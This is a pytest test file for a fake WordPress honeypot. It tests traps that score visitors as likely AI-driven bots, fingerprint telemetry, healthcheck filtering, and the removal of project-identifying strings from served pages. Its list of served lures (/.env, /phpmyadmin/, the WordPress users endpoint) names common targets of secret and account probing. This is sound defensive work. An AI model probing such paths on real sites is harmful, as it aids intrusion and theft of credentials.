        "Connection": "keep-alive",
        "Referer": "http://testserver/",
    }
    for i in range(5):
        c.get("/wp-login.php", headers=fixed_headers)
    logs = _read_logs(log_file)
    traps = [e for e in logs if e.get("trap_type") == "constant_header_order"]
    assert len(traps) >= 1
    assert traps[0]["technique"] == "invariant_header_insertion_order"
    assert traps[0]["ai_score_delta"] == 20


def test_incomplete_form_submission_trap(client):
    c, log_file = client
    # POST wp-login with username but no password
    c.post("/wp-login.php", data={"log": "admin", "pwd": "", "action": "login"})
    logs = _read_logs(log_file)
    traps = [e for e in logs if e.get("trap_type") == "incomplete_form_submission"]
    assert len(traps) == 1
    assert traps[0]["form_field_completion_rate"] == 0.5
    assert traps[0]["ai_score_delta"] == 15


def test_form_field_completion_rate_logged_on_login(client):
    c, log_file = client
    c.post("/wp-login.php", data={"log": "admin", "pwd": "secret123", "action": "login"})
    logs = _read_logs(log_file)
    login_events = [e for e in logs if e.get("event") == "login_attempt"]
    assert login_events
    assert login_events[0]["form_field_completion_rate"] == 1.0
    assert login_events[0]["username_present"] is True
    assert login_events[0]["password_present"] is True


def test_fp_js_new_probes_logged_in_client_telemetry(client):
    c, log_file = client
    resp = c.post(
        "/api/_telemetry",
        json={
            "v": 1,
            "webgl_renderer": "Intel Iris OpenGL Engine",
            "audio_sample_rate": 44100,
            "screen_w": 1920,
            "screen_h": 1080,
            "screen_color_depth": 24,
            "device_pixel_ratio": 1.0,
            "font_hash": -123456789,
            "speech_voices_count": 17,
            "page_load_ms": 1200,
            "connection_type": "4g",
        },
    )
    assert resp.status_code == 204
    logs = _read_logs(log_file)
    telem = [e for e in logs if e.get("event") == "client_telemetry"]
    assert len(telem) == 1
    assert telem[0]["fp_screen_w"] == 1920
    assert telem[0]["fp_screen_h"] == 1080
    assert telem[0]["fp_device_pixel_ratio"] == 1.0
    assert telem[0]["fp_font_hash"] == -123456789
    assert telem[0]["fp_speech_voices_count"] == 17
    assert telem[0]["fp_page_load_ms"] == 1200
    assert telem[0]["fp_connection_type"] == "4g"


# ── Healthcheck suppression ──────────────────────────────────────────────────
# The Docker healthcheck (docker-compose.yml) hits /wp-login.php from
# 127.0.0.1 with Python's urllib every 30s. These loopback requests carry no
# X-AISec-Session header and polluted ~43% of honeypot events, corrupting
# SIEM metrics and correlation coverage. _log_event must suppress them.


class _FakeClient:
    """Minimal stand-in for request.client — lets us set .host to loopback."""

    def __init__(self, host: str):
        self.host = host


def test_is_healthcheck_detects_urllib_loopback():
    """The healthcheck signature: loopback + /wp-login.php + Python-urllib UA."""
    from starlette.requests import Request

    scope = {
        "type": "http",
        "method": "GET",
        "path": "/wp-login.php",
        "headers": [(b"user-agent", b"Python-urllib/3.12")],
        "client": ("127.0.0.1", 12345),
        "query_string": b"",
    }
    request = Request(scope)
    assert hp._is_healthcheck(request) is True


def test_is_healthcheck_false_for_non_loopback():
    """An external attacker can never trigger the healthcheck filter."""
    from starlette.requests import Request

    scope = {
        "type": "http",
        "method": "GET",
        "path": "/wp-login.php",
        "headers": [(b"user-agent", b"Python-urllib/3.12")],
        "client": ("172.18.0.3", 12345),
        "query_string": b"",
    }
    request = Request(scope)
    assert hp._is_healthcheck(request) is False


def test_is_healthcheck_false_for_browser_ua():
    """A real browser on loopback must not be suppressed."""
    from starlette.requests import Request

    scope = {
        "type": "http",
        "method": "GET",
        "path": "/wp-login.php",
        "headers": [(b"user-agent", b"Mozilla/5.0")],
        "client": ("127.0.0.1", 12345),
        "query_string": b"",
    }
    request = Request(scope)
    assert hp._is_healthcheck(request) is False


def test_is_healthcheck_false_for_urllib_on_other_path():
    """Python-urllib on a non-healthcheck path must not be suppressed —
    an attacker could reuse urllib and we don't want to hide them."""
    from starlette.requests import Request

    scope = {
        "type": "http",
        "method": "GET",
        "path": "/wp-admin/",
        "headers": [(b"user-agent", b"Python-urllib/3.12")],
        "client": ("127.0.0.1", 12345),
        "query_string": b"",
    }
    request = Request(scope)
    assert hp._is_healthcheck(request) is False


def test_healthcheck_integration_suppresses_log(client, monkeypatch):
    """End-to-end: when _is_healthcheck returns True, _log_event writes nothing."""
    c, log_file = client
    # Force the filter to True (simulates real loopback healthcheck — the
    # TestClient uses 'testclient' as peer host, not 127.0.0.1).
    monkeypatch.setattr(hp, "_is_healthcheck", lambda _req: True)
    c.get("/wp-login.php", headers={"User-Agent": "Python-urllib/3.12"})
    logs = _read_logs(log_file)
    assert logs == [], "healthcheck request should produce no log entry"


def test_real_attacker_still_logged_when_filter_active(client, monkeypatch):
    """When _is_healthcheck is False (normal traffic), logging works as before."""
    c, log_file = client
    monkeypatch.setattr(hp, "_is_healthcheck", lambda _req: False)
    c.get("/wp-login.php", headers={"User-Agent": "curl/8.0"})
    logs = _read_logs(log_file)
    assert len(logs) == 1
    assert logs[0]["path"] == "/wp-login.php"


# Public-surface de-branding guard.
#
# The honeypot is reachable from the Internet, so anything it serves lands in
# the HTTP banners Shodan and Censys archive. A single project-identifying
# string there is a permanent cross-deployment signature: it identifies every
# host running this codebase, and the archive is not retroactively editable.

_PUBLIC_SURFACE = (
    "/",
    "/wp-login.php",
    "/robots.txt",
    "/llms.txt",
    "/.well-known/tdmrep.json",
    "/.env",
    "/readme.html",
    "/license.txt",
    "/wp-json/",
    "/wp-json/wp/v2/users",
    "/sitemap.xml",
    "/feed/",
    "/phpmyadmin/",
    "/this-path-does-not-exist",
)

_FORBIDDEN_PUBLIC_MARKERS = ("aisec", "aiseclab", "honeypot", "defensestack")


@pytest.mark.parametrize("path", _PUBLIC_SURFACE)
def test_public_surface_carries_no_project_marker(client, path):
    c, _ = client
    resp = c.get(path)
    headers = " ".join(f"{k}: {v}" for k, v in resp.headers.items()).lower()
    body = resp.text.lower()
    for marker in _FORBIDDEN_PUBLIC_MARKERS:
        assert marker not in headers, f"{marker!r} leaked in headers of {path}"
        assert marker not in body, f"{marker!r} leaked in body of {path}"


def test_session_cookie_name_is_not_project_specific(client):
    c, _ = client
    resp = c.get("/")
    cookie_header = resp.headers.get("set-cookie", "").lower()
    assert cookie_header, "the session cookie should still be set"
    for marker in _FORBIDDEN_PUBLIC_MARKERS:
        assert marker not in cookie_header
    assert hp._SESSION_COOKIE == "PHPSESSID"


def test_wp_nonce_is_not_constant_across_renders(client):
    """A hardcoded nonce made two fetches byte-identical on every deployment."""
    c, _ = client
    nonces = set()
    for _ in range(3):
        body = c.get("/wp-login.php").text
        nonces.update(re.findall(r'name="_wpnonce" value="([0-9a-f]+)"', body))
    assert len(nonces) > 1, "the _wpnonce must change between renders"
